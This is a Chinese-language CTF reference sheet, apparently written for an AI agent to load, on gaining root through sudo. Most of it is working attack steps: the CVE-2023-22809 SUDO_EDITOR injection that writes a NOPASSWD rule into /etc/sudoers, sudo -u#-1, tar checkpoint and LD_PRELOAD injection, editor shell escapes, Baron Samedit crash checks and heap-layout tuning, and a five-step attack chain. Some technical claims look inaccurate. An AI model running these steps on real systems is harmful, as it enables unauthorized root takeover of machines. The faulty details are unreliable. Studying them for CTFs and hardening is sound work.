---
title: "CTF Pwn - sudo 提权漏洞族"
categories: ["pwn"]
topics:
  - "sudoers 解析与 sudo 权限模型"
  - "Baron Samedit（CVE-2021-3156）堆溢出"
  - "sudoedit -e 与 CVE-2023-22809 编辑器绕过"
  - "CVE-2019-14287 与 CVE-2019-18634"
  - "sudoers 配置误用与通配符注入"
  - "版本判定、崩溃自检与加固"
signals:
  - "sudo --version 输出 1.8.2–1.9.5p1"
  - "sudo -l 出现 NOPASSWD 或 (ALL) ALL"
  - "sudoedit -s '\\' 后跟长串导致段错误"
  - "sudo -e 允许编辑任意文件且 SUDO_EDITOR 可设"
  - "sudo -u#-1 id 返回 uid=0"
  - "sudoers 中存在 wildcard 规则（/usr/bin/tar *）"
  - "env_keep 包含 LD_PRELOAD 或 PYTHONPATH"
load_when: "题目给出 sudo 版本、sudo -l 输出、sudoedit 用法或要求从普通用户提权时加载本文"
---

# CTF Pwn - sudo 提权漏洞族

> **适用版本**：sudo 1.8.0–1.9.12p2 各分支；CVE-2021-3156 影响 1.8.2–1.8.31p2 与 1.9.0–1.9.5p1；CVE-2023-22809 影响 1.8.0–1.9.12p1；CVE-2019-14287 影响 <1.8.28
> **最后更新**：2026-12-13
> **覆盖**：sudoers 解析模型、Baron Samedit 堆溢出与崩溃自检、sudoedit 编辑器绕过、-u#-1 与 pwfeedback、配置误用与加固
> **参考**：Qualys 公告、sudo 官方公告与仓库、sudoers(5)、NVD、blasty PoC
> 

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到 `sudo --version` 输出 `1.9.5p1` 及以下（且 ≥1.8.2）**：说明 Baron Samedit 窗口打开，可直接用 `sudoedit -s` 崩溃自检验证。
- **看到 `sudo --version` 落在 `1.8.0–1.9.12p1`**：说明 CVE-2023-22809 也适用，若 `sudo -l` 允许 `sudoedit` 任一文件，优先走编辑器绕过（无需内存破坏）。
- **看到 `sudo -l` 里出现 `NOPASSWD: ALL` 或 `(ALL) ALL`**：说明不需要漏洞，直接 `sudo -i`；先确认再谈 CVE，避免把简单题做复杂。
- **看到 `sudo -l` 允许 `sudoedit` 且参数是目录或通配符**：说明可编辑范围被放宽，配合 `SUDO_EDITOR`/`EDITOR` 注入即可改 `/etc/sudoers`。
- **看到 `sudoedit -s '\' $(python3 -c 'print("A"*1000)')` 返回段错误**：说明堆溢出可触发（未修复），这是 CVE-2021-3156 最可靠的一行判据。
- **看到 `sudo -u#-1 id` 返回 `uid=0(root)`**：说明 CVE-2019-14287 可用，前提是 sudoers 里有「限制为某非 root 用户」的规则。
- **看到 sudoers 里有 `/usr/bin/tar *`、`/bin/chmod *` 这类通配规则**：说明可通过参数注入（`--checkpoint-action=exec`、`--reference`）执行命令，不必打内存漏洞。
- **看到 `env_keep += LD_PRELOAD` 或 `env_keep += PYTHONPATH`**：说明环境变量可穿透 sudo，直接 `LD_PRELOAD=./x.so sudo -l` 即可 root 执行。
- **看到 `sudo -l` 允许 `/usr/bin/tee`、`/bin/cp`、`/usr/bin/install`**：说明可直接以 root 覆盖任意文件，优先改 `/etc/sudoers.d/` 而非打 CVE。
- **看到 `/etc/sudoers` 可写或 `visudo` 无密码**：说明配置层已失守，改规则比利用二进制快。
- **看到 sudo 版本 ≥1.9.5p2 且 ≥1.9.12p2**：说明两个主漏洞均已修复，转配置误用或 `sudo -l` 路线。
- **看到 `/etc/sudoers` 的 mtime 明显晚于包安装时间**：说明有人手改过规则，先 `visudo -c` 确认语法未被破坏，再读规则。

决策树（看到 X → 下一步）：

- **任意 `NOPASSWD` 规则** → 直接执行；若命令可逃逸（`vi`、`less`、`find`、`awk`）→ 用 `:!sh` 一类技巧。
- **允许 `sudoedit` 且版本 ≤1.9.12p1** → 走 CVE-2023-22809（Step 4），成功率最高。
- **版本 ≤1.9.5p1 且允许 `sudo -s`/`sudoedit -s`** → 走 Baron Samedit（Step 3），但先做崩溃自检。
- **版本 <1.8.28 且规则限定用户** → 试 `sudo -u#-1`，一行验证。
- **sudoers 通配规则** → 查该命令的参数注入点（tar/chmod/rsync/tee）。
- **`env_keep` 含危险变量** → `LD_PRELOAD`/`PYTHONPATH`/`PERL5LIB` 注入。
- **什么都不可用** → 检查 `pkexec`、SUID 列表、cron，转其他提权面。

按序补测清单（命中即止）：

1. `sudo --version | head -3; sudo -V | grep -i 'Sudo version'`
2. `sudo -l`
3. `sudoedit -s '\' $(python3 -c 'print("A"*1000)') 2>&1 | tail -2`
4. `sudo -u#-1 id`
5. `sudo -l | grep -E 'NOPASSWD|sudoedit|env_keep'`
6. `cat /etc/sudoers 2>/dev/null; ls -l /etc/sudoers.d/`

## 核心知识点

### sudo 的执行模型与 sudoers 解析

- `sudo` 是 setuid-root 二进制，读取 `/etc/sudoers` 与 `/etc/sudoers.d/*`，按「用户 → 主机 → 命令」三元组匹配，匹配成功且认证通过后以目标用户 `execve`。
- 解析分两阶段：`sudoers` 插件把策略文件编译成内部结构（`struct sudoers_parse_tree`），再对命令行做 `parse_args()`；漏洞多出在第二阶段对 `user_args` 的处理。
- `sudo -l` 输出的是「当前用户被允许的命令」；`sudo -ll` 给出更详细的长格式，包含 `Runas` 与 `Tags`（`NOPASSWD`、`SETENV`、`LOG_INPUT`）。
- `sudo -s` 与 `sudoedit`（等价 `sudo -e`）走不同分支：前者拼 shell 命令行，后者把文件列表交给编辑器；两条分支共用 `set_cmnd()` 的参数拼接逻辑，这正是 CVE-2021-3156 的入口。
- `sudo` 会清理环境变量，但 `env_keep`、`env_check`、`env_delete` 三个列表决定哪些变量被保留；`env_keep += LD_PRELOAD` 是经典误配。
- `Defaults` 行里的 `secure_path` 决定 sudo 执行时的 `PATH`，绕过 `secure_path` 的通配规则注入是常见考点。
- `visudo -c` 可校验语法；比赛里若拿到 root 但 `sudo` 报语法错，先跑 `visudo -c` 定位行号。
- 规则里的 `/usr/bin/tar *` 只放行 tar，但它放行的是**全部参数**，因此参数注入点就等于命令执行点。
- `(ALL : ALL)` 两段分别是 runas 用户与 runas 组，只写 `(ALL)` 时组继承调用者——判断 `-u#-1` 一类边界必须理解这一层。
- `Defaults!cmnd` 可按命令局部覆盖（例如只对 `sudoedit` 关掉 `env_reset`），这种「范围极小的松口」最容易被忽略。

### Baron Samedit：set_cmnd 与 parse_args 的越界

- 根因在 `plugins/sudoers/sudoers.c` 的 `set_cmnd()`：它把 `argv` 拼成一个以空格分隔的字符串 `user_args`，交给 `sudoers` 的 `parse_args()` 做转义还原。
- 当命令行参数以反斜杠结尾（如 `sudoedit -s '\' AAAA...`）时，`parse_args()` 在还原转义时多写一个 `\0`，越过 `user_args` 缓冲区末尾一字节。
- 触发条件：以 `sudoedit`（或 `sudo -s`）方式调用，且最后一个参数以 `\` 结尾；`sudo -s` 需要用户被允许执行任意命令，`sudoedit -s` 只需被允许编辑任一文件。
- 影响范围：1.8.2–1.8.31p2、1.9.0–1.9.5p1；修复版本 1.9.5p2，补丁把循环边界从 `<=` 改为 `<` 并增加长度检查。
- 单字节越界本身不足以直接 getshell，需要堆布局：让被越界的 `\0` 落在相邻 `struct sudoers_parse_tree` 或 `service_user` 的指针低字节上，改变后续解析/加载路径。
- 公开 PoC（blasty 版）走 glibc NSS 路线：把越界写落到 `service_user` 结构，使 sudo 在解析后加载攻击者目录下的 `libnss_*.so`，从而以 root 执行。
- 稳定性差是常态：不同 glibc 版本、不同 `sudoers` 内容会改变堆布局，同一 PoC 在一台机器成功、另一台崩溃是正常现象。
- 判据只有一条最可靠：`sudoedit -s '\' $(python3 -c 'print("A"*1000)')` 若段错误则未修复；返回 `sudoedit: ...` 或 `usage` 则已修复。
- 崩溃样本本身就是证据：把 `sudo -V | head -1` 与 `dmesg | tail` 里的 `sudo[...]: segfault at ...` 一起留存，可证明「未修复」而非猜测。
- 修复补丁除边界检查外，还把 `user_args` 的分配改为 `realloc` 后显式截断；对比 `set_cmnd()` 的新旧实现即可判断是否 backport。

```bash
# 崩溃自检（无副作用，仅触发解析）
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
# 未修复：Segmentation fault (core dumped)
# 已修复：sudoedit: AAAA...: command not found  /  usage 提示
```

### 堆布局与利用要点

- 目标是把越界的 `\0` 写到「下一次分配/下一次解析会用到的指针」上；优先选择 `service_user`（NSS 加载）、`sudoers_parse_tree`（命令匹配）、`cmnd_args`（参数拼接）。
- 布局手段：通过 `-s` 后跟不同长度的参数控制 `user_args` 的分配尺寸，使其落在目标 chunk 之前；再用 `sudoedit -s` 的参数个数控制后续分配。
- 越界写的是 `\0`，只能「清零最低字节」；因此目标通常是指针的低字节，效果是让指针指向附近可控区域（如把 `libnss_` 路径指到攻击者目录）。
- 利用需要多次尝试：每次崩溃说明布局偏差，调整参数长度（常以 8/16 字节为步长）重试，直至不崩且成功加载 `.so`。
- ASan 构建可直接看到越界距离：`./configure --enable-sanitizer` 或 `CFLAGS="-fsanitize=address"` 后跑自检命令，报 `WRITE of size 1` 即确认。
- 失败最常见的原因是 sudoers 里没有允许 `sudoedit` 的规则，导致在 `set_cmnd()` 之前就被拒绝；先用 `sudo -l` 确认有 `sudoedit` 权限。
- 另一个常见原因是发行版打了 backport 但版本号未变；以「崩溃与否」而非版本号为准。
- 若 `sudoedit` 不可用但 `sudo -s` 可用，`user_args` 的长度同样由 `-s` 之后的参数决定，可等价地控制分配尺寸。
- 扫参数空间时按「参数总长 / 是否崩溃 / 是否加载 .so」三列建表，才能看出布局边界，而不是盲试。

### sudoedit -e 与 CVE-2023-22809

- `sudoedit` 的语义是「以 root 身份把文件复制到临时目录，编辑后再写回」，因此它本身不直接给 root shell，但给「以 root 写任意文件」的能力。
- 漏洞点在于 `sudoedit` 构造编辑器命令行时，把 `SUDO_EDITOR`/`VISUAL`/`EDITOR` 的内容按空格拆成参数追加，未过滤 `--` 分隔符。
- 于是 `SUDO_EDITOR="vim -- /etc/sudoers"` 会让编辑器把 `/etc/sudoers` 当作「要编辑的文件」，而 sudo 只检查了原始参数列表里的路径。
- 前提：当前用户被允许 `sudoedit` 至少一个文件（哪怕是一个无关的 `/tmp/x`），且 sudo 版本 ≤1.9.12p1。
- 利用步骤：`export SUDO_EDITOR="vim -- /etc/sudoers" && sudo -e /tmp/x`，在 vim 里写入一行 `pwn ALL=(ALL) NOPASSWD: ALL` 保存，随后 `sudo -i`。
- 无交互环境下可用 `SUDO_EDITOR="ed -- /etc/sudoers"` 或 `SUDO_EDITOR="sed -i -- /etc/sudoers"` 直接非交互写入。
- 判据：`sudo -e` 后 `sudo -l` 里多出规则，或 `/etc/sudoers` 的 mtime 变化；失败时检查 `sudo -l` 是否真的允许 `sudoedit`。
- 修复：1.9.12p2 起拒绝环境变量里的 `--` 与额外文件参数，并校验编辑器命令中不允许出现未授权路径。
- 部分发行版把 `sudoedit` 编为 `sudo -e` 的别名，`SUDO_EDITOR` 注入仍然有效，因为漏洞在 `sudoedit` 的参数拼装而非 `set_cmnd()`。
- 允许一次编辑多个文件时，注入的 `--` 之后可再跟一个路径，形成「检查 A、写 B」的错位，这是 CVE-2023-22809 的最短利用形式。

```bash
# 前提：sudo -l 里有 (root) sudoedit /tmp/x
export SUDO_EDITOR="vim -- /etc/sudoers"
sudo -e /tmp/x          # 在 vim 中追加: pwn ALL=(ALL) NOPASSWD: ALL
sudo -i                 # 直接 root
```

### 配置误用：比 CVE 更常见的路线

- **`NOPASSWD: ALL`**：`sudo -i` 直接 root，无技术门槛；判据是 `sudo -l` 首行含 `(ALL : ALL) NOPASSWD: ALL`。
- **允许特定编辑器**：`/usr/bin/vi`、`/usr/bin/less`、`/usr/bin/find`、`/usr/bin/awk` 都有逃逸手法（`:` 后 `!sh`、`!` 命令、`-exec`）。
- **通配符规则**：`sudo /usr/bin/tar -cf /dev/null *` 可被 `--checkpoint-action=exec=sh` 利用；`/bin/chmod *` 可配合 `--reference` 改任意文件权限。
- **`sudo -u#-1`**：CVE-2019-14287，sudo 把 `-u#-1` 解析成 uid 4294967295 后回绕为 0；前提是规则限定为非 root 用户（如 `(ALL, !root) /bin/bash`）。
- **`pwfeedback`**：CVE-2019-18634，`Defaults pwfeedback` 开启时输入超长密码触发栈溢出；判据是 `sudo -l` 里出现 `pwfeedback` 或交互时密码回显星号。
- **`env_keep += LD_PRELOAD`**：`LD_PRELOAD=/tmp/x.so sudo -l` 以 root 加载 `.so`；判据是 `sudo -V` 输出里 `LD_PRELOAD` 未被删除。
- **`sudoers.d` 权限过宽**：`/etc/sudoers.d/` 可写或文件属主非 root，直接新增规则；判据是 `ls -ld /etc/sudoers.d` 权限含 group write。
- **`secure_path` 缺失**：`Defaults secure_path` 未设时，`PATH` 可影响 sudo 内部调用的辅助程序。
- **`Defaults !authenticate`**：等价于全局 NOPASSWD，`sudo -l` 不一定显式打印，最容易被漏看；判据是 `sudo -n -l` 直接返回规则而无密码提示。
- **`/etc/sudoers.d/` 里文件名含 `.`**：sudo 默认忽略带点的规则文件，这是「写了规则却不生效」的常见原因之一。

### 版本判定与加固

| 版本区间 | 关键缺陷 | 判据 |
| --- | --- | --- |
| 1.8.2–1.8.31p2 | CVE-2021-3156 堆溢出 | `sudoedit -s '\'` 崩溃 |
| 1.9.0–1.9.5p1 | CVE-2021-3156 堆溢出 | 同上 |
| 1.8.0–1.9.12p1 | CVE-2023-22809 编辑器绕过 | `SUDO_EDITOR="vim -- /etc/sudoers"` 生效 |
| <1.8.28 | CVE-2019-14287 uid 回绕 | `sudo -u#-1 id` 返回 root |
| 1.7.1–1.8.30 + pwfeedback | CVE-2019-18634 栈溢出 | 密码输入超长崩 |

- 版本读取优先级：`sudo -V | head -1` > `sudo --version` > `dpkg -l sudo` > `strings /usr/bin/sudo | grep -m1 'Sudo version'`。
- 崩溃自检是唯一可靠的「是否可利用」判据，版本号只用于选择 PoC。
- 加固：升级到 ≥1.9.12p2、移除 `NOPASSWD: ALL`、用 `sudoedit` 时限制 `SUDO_EDITOR` 白名单、`Defaults env_reset`、`Defaults secure_path=...`、`/etc/sudoers` 权限 0440。
- 从镜像反查版本：`dpkg -S /usr/bin/sudo` 拿包名，`apt-cache policy sudo` 看已装与候选版本，比 `strings` 更准。
- 补丁核验：`apt-get changelog sudo | grep -i 'CVE-2021-3156'` 能直接看到发行版是否 backport，避免被「版本号没变」误导。

## 攻击链与解题流程

### Step 1 枚举 sudo 权限与版本

**目的**：先排除「配置已经给了 root」这种零成本路线，再决定是否需要打 CVE。

**命令**：`sudo -n -l 2>/dev/null; sudo --version | head -1; ls -l /etc/sudoers /etc/sudoers.d/ 2>/dev/null`

**失败分支**：`sudo -l` 需要密码而当前无密码时，用 `sudo -n -l` 看免密规则；完全无输出说明当前用户不在 sudoers 中，转 SUID/`pkexec` 路线；`sudo` 不存在则直接放弃本专题。

### Step 2 选择路线（配置 / sudoedit / 堆溢出）

**目的**：按「成本从低到高」排序，避免一上来就写堆利用。

**命令**：`sudo -l | grep -E 'NOPASSWD|sudoedit|env_keep|tar|vi|less|find'`

**失败分支**：`sudo -l` 输出里没有任何可利用项且版本在窗口内 → 转 Step 3 崩溃自检；若版本已修复且无配置误用 → 转 Step 5 的其他提权面。

### Step 3 崩溃自检与 Baron Samedit

**目的**：确认堆溢出是否真实存在，并在存在时构造稳定利用。

**命令**：`sudoedit -s '\' $(python3 -c 'print("A"*1000)') 2>&1 | tail -2`；确认崩溃后按 PoC 调整参数长度（8 字节步长）重试。

**失败分支**：不崩溃说明已修复 → 立刻转 Step 4；崩溃但无法 getshell → 换 `sudo -s` 分支（需 `sudo -l` 允许 ALL），或改打 NSS 加载路径（把 `.so` 放到 `libnss_x/` 目录）。

### Step 4 sudoedit 编辑器绕过（CVE-2023-22809）

**目的**：在无需内存破坏的前提下，以 root 写 `/etc/sudoers` 完成提权。

**命令**：`sudo -l | grep sudoedit` 确认前提，然后 `SUDO_EDITOR="vim -- /etc/sudoers" sudo -e /tmp/x`，在编辑器内追加 `pwn ALL=(ALL) NOPASSWD: ALL`。

**失败分支**：`sudo -e` 报 `not allowed` → 前提不成立，回到 Step 3；编辑器被限制为白名单 → 改用 `SUDO_EDITOR="ed -- /etc/sudoers"` 或 `VISUAL`；写入后不生效 → `visudo -c` 检查语法，或改用 `/etc/sudoers.d/` 新文件。

### Step 5 验证与收敛

**目的**：确认提权成功且可复现，避免把「命令执行了」当成「拿到 root」。

**命令**：`id; sudo -n -l; cat /flag; ls -l /etc/sudoers`

**失败分支**：`id` 非 0 → 检查是否只在子 shell 生效（`sudo -i` 而非 `sudo sh -c`）；`sudo -l` 无新规则 → 编辑器没写回（看临时文件路径与 `sudoedit` 报错）；完全失败 → 保留崩溃样本与 `sudo -V` 输出作为结论。

## 常见变体与绕过

- **`sudo -s` 而非 `sudoedit`**：`sudo -s '\' AAAA` 同样触发，但需要用户被允许执行任意命令；判据是 `sudo -l` 含 `(ALL) ALL`。
- **`sudoedit` 被限制为目录**：允许编辑 `/etc/` 下任意文件时，直接改 `sudoers.d`；判据是 `sudo -l` 的命令行以 `/` 结尾。
- **编辑器白名单**：`SUDO_EDITOR` 被忽略而走 `VISUAL`/`EDITOR`；判据是设置后 `sudo -e` 仍弹默认编辑器，三个变量都试。
- **发行版 backport**：版本号未变但已修；判据是崩溃自检不触发，以行为为准。
- **`sudo -u#-1` 被规则挡住**：规则写成 `(ALL, !root)` 才可利用；判据是 `sudo -l` 里出现 `!root`。
- **`pwfeedback` 未开启**：CVE-2019-18634 不可用；判据是 `/etc/sudoers` 无 `pwfeedback` 行。
- **`NOPASSWD` 但命令受限**：只能执行特定命令时，走该命令的逃逸（`tar --checkpoint-action`、`find -exec`、`awk 'BEGIN{system("sh")}'`）。
- **`env_keep` 包含 `PYTHONPATH`**：`PYTHONPATH=/tmp sudo -l` 时若 sudo 内部调用 python 即被执行；判据是 `sudo -V` 显示该变量保留。
- **`sudo` 版本读取被裁剪**：`sudo -V` 报错时读二进制字符串或包数据库；判据是 `dpkg -l sudo` 的版本行。
- **只允许 `sudo -l`**：看似无害，但 `-l` 也会解析 sudoers，解析期漏洞仍可触发；判据是允许命令列表里只有 `list`。
- **`sudoedit` 白名单只放 `/etc/hosts`**：仍可用 `--` 注入把目标换成 `/etc/sudoers`；判据是 `sudo -l` 出现 `sudoedit /etc/hosts`。
- **`sudo` 被替换为包装脚本**：`type -a sudo` 出现非 `/usr/bin/sudo` 路径时，包装脚本自身可能以 root 运行且不过滤参数。
- **`SUDO_ASKPASS` 可设且能带 `-A`**：无 tty 环境下自定义 askpass 程序被 sudo 调用，若该程序可控即可借 root 身份执行。
- **允许 `-R`/`-D` 的规则**：`sudo -R /tmp/x /bin/sh` 可在攻击者准备的 chroot 中执行，从而绕过命令白名单。

## 工具与脚本模板

- `sudo -n -l`：非交互列权限，最快速的「有没有 sudo 权限」判断。
- `sudo -ll`：长格式输出，含 `Runas` 与 tags，便于找 `sudoedit`/`NOPASSWD`。
- `sudo --version | head -1`：一行的版本号，配合版本窗口表选 PoC。
- `sudo -V`：完整构建信息，含 `env_keep` 与 `pwfeedback` 等编译/配置项。
- `sudoedit -s '\' $(python3 -c 'print("A"*1000)')`：Baron Samedit 崩溃自检，无副作用。
- `sudo -u#-1 id`：CVE-2019-14287 一行验证。
- `visudo -c`：校验 sudoers 语法，改完必跑。
- `dpkg -l sudo` / `rpm -q sudo`：发行版版本与 backport 号。
- `gdb --args sudo -s '\' AAAA`：本地复现时看崩溃点是否在 `parse_args`。
- `CFLAGS="-fsanitize=address -g" ./configure && make`：源码题下直接看越界距离。
- `strings /usr/bin/sudo | grep -m1 'Sudo version'`：版本被裁剪时的兜底。
- `find / -perm -4000 -type f 2>/dev/null`：SUID 全枚举，用于对比是否还有别的提权点。
- `sudo -n -l | sed -n '/may run/,$p'`：截出「可执行命令」段落，避免被长输出淹没。
- `apt-cache policy sudo; dpkg -S /usr/bin/sudo`：确认包管理与 backport 状态，比版本号更可靠。
- `getcap -r / 2>/dev/null`：`sudo` 本身不带 capability，但同机其他二进制可能带，一起枚举。
- `sudo -V | grep -E 'env_keep|pwfeedback|secure_path'`：一条命令确认三类环境与配置风险。

```python
#!/usr/bin/env python3
# 依赖：标准库。用途：解析 sudo -l 输出，标出可直接利用的规则（本地静态分析，不执行）
import re, subprocess

def run(cmd):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True,
                              text=True, timeout=10).stdout
    except Exception:
        return ''

out = run('sudo -n -l 2>/dev/null') or run('sudo -l 2>/dev/null')
flags = []
if 'NOPASSWD' in out or '(ALL : ALL) ALL' in out:
    flags.append('NOPASSWD/ALL -> sudo -i')
if re.search(r'sudoedit', out):
    flags.append('sudoedit -> CVE-2023-22809 (<=1.9.12p1)')
for soft in ('/vi', '/vim', '/less', '/find', '/awk', '/tar', '/chmod', '/tee'):
    if soft in out:
        flags.append(f'allowed {soft} -> shell escape / arg injection')
if 'env_keep' in out and ('LD_PRELOAD' in out or 'PYTHONPATH' in out):
    flags.append('env_keep dangerous -> preload injection')

ver = run('sudo --version 2>/dev/null').strip().splitlines()
print('[version]', ver[0] if ver else 'unknown')
for f in flags or ['no direct rule found']:
    print('[rule]', f)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `sudoedit -s '\' AAAA` 无崩溃 | 已修复或未允许 sudoedit | 换 `sudo -s` 分支或转 CVE-2023-22809 |
| 崩溃但拿不到 shell | 堆布局不匹配（glibc/sudoers 内容差异） | 以 8 字节步长调整参数长度，或改打 NSS 加载路径 |
| `sudo -e` 报 `not allowed` | 没有 sudoedit 规则，或路径不在白名单 | 换允许的文件/目录，或回到堆溢出路线 |
| 写入 sudoers 后 `sudo -i` 仍要密码 | 语法错误导致整份 sudoers 被忽略 | `visudo -c` 校验，改写到 `/etc/sudoers.d/` 新文件 |
| `sudo -u#-1` 返回权限拒绝 | sudoers 规则未限定非 root 用户 | 该 CVE 不适用，转其他路线 |
| 版本显示已修复但行为异常 | 发行版 backport 与版本号不同步 | 以崩溃自检与 `sudo -V` 为准 |
| `NOPASSWD` 规则存在但命令不可逃逸 | 命令无 `!sh`/`-exec` 之类逃逸点 | 找该命令的参数注入（tar/chmod/tee），或组合多条规则 |
| 规则列出但执行仍要密码 | 规则带 `PASSWD` 标签，或被 `Defaults !authenticate` 之外的策略覆盖 | `sudo -ll` 看 tags，必要时改走 sudoedit 分支 |

验证判据（满足才算成立）：

- 验证：`sudoedit -s '\' AAAA` 触发 `Segmentation fault` 且 `dmesg` 有 sudo 的 segfault 记录，才算堆溢出真实存在。
- 验证：`id` 在 `sudo -i` 后输出 `uid=0(root) gid=0(root)`，才算提权成功（不是仅某条命令以 root 运行）。
- 验证：`/etc/sudoers` 的 mtime 变化且 `visudo -c` 返回 0，才算 CVE-2023-22809 写回成功。
- 验证：`sudo -l` 新增的规则在**新会话**里仍生效，才算规则真正落盘。
- 验证：`sudo -V` 输出的 `Sudo version` 与 `dpkg -l sudo` 一致，才能用版本表下结论。
- 验证：`ls -l /etc/sudoers.d/` 中新文件属主为 root 且权限 0440，才算「写回成功且不会被 sudo 忽略」。
- 验证：`su - pwn` 开全新会话后 `sudo -n -l` 仍能看到新规则，才算持久化而非当前 shell 的缓存错觉。

## 进阶方向

- 在同一 glibc 版本上改变 sudoers 内容（有无 `sudoedit` 规则、不同 `Defaults`），观察 Baron Samedit 的可利用性变化，量化「配置 → 堆布局」的关系。
- 复现 blasty 的 NSS 路线并在 `LD_DEBUG=libs` 下观察 `libnss_*.so` 的搜索顺序，验证 `service_user` 低字节清零的实际效果。
- 把 CVE-2023-22809 的 `--` 注入扩展到其他环境变量（`VISUAL`、`SUDO_EDITOR` 混合），测试不同编辑器的解析差异。
- 研究 `sudo -u#-1` 在不同 sudoers 写法下的可达性矩阵（`(ALL, !root)`、`(ALL:ALL)`、`(root)`）。
- 对 `env_keep` 做系统性检查：列出所有能导致代码执行的保留变量（`LD_PRELOAD`、`LD_LIBRARY_PATH`、`PYTHONPATH`、`PERL5LIB`、`BASH_ENV`）。
- 在容器里构造「sudo 版本新但 sudoers 误配」的题，验证「配置 > CVE」的优先级，并整理成决策表。
- 对比 Ubuntu 与 Debian 的 sudo 补丁集，整理「同一版本号、不同可利用性」的对照表，作为读版本号时的修正项。
- 研究 `--with-selinux`、`--enable-zlib` 等编译选项对攻击面的影响，验证同一上游版本在不同构建下的可达路径差异。

## 参考来源

- Qualys，Baron Samedit：Heap-Based Buffer Overflow in Sudo（CVE-2021-3156），https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt （访问于 2026-12-13）
- sudo 官方安全公告列表，https://www.sudo.ws/security/advisories/ （访问于 2026-12-13）
- sudo 官方源码仓库，https://github.com/sudo-project/sudo （访问于 2026-12-13）
- sudoers(5) 手册（规则语法、Defaults、env_keep），https://man7.org/linux/man-pages/man5/sudoers.5.html （访问于 2026-12-13）
- sudoedit(8) 手册（-e 与编辑器调用），https://man7.org/linux/man-pages/man8/sudoedit.8.html （访问于 2026-12-13）
- NVD，CVE-2021-3156（sudo 堆溢出），https://nvd.nist.gov/vuln/detail/CVE-2021-3156 （访问于 2026-12-13）
- NVD，CVE-2023-22809（sudoedit 环境变量绕过），https://nvd.nist.gov/vuln/detail/CVE-2023-22809 （访问于 2026-12-13）
- NVD，CVE-2019-14287（sudo -u#-1 uid 回绕），https://nvd.nist.gov/vuln/detail/CVE-2019-14287 （访问于 2026-12-13）
- blasty，CVE-2021-3156 PoC 仓库，https://github.com/blasty/CVE-2021-3156 （访问于 2026-12-13）
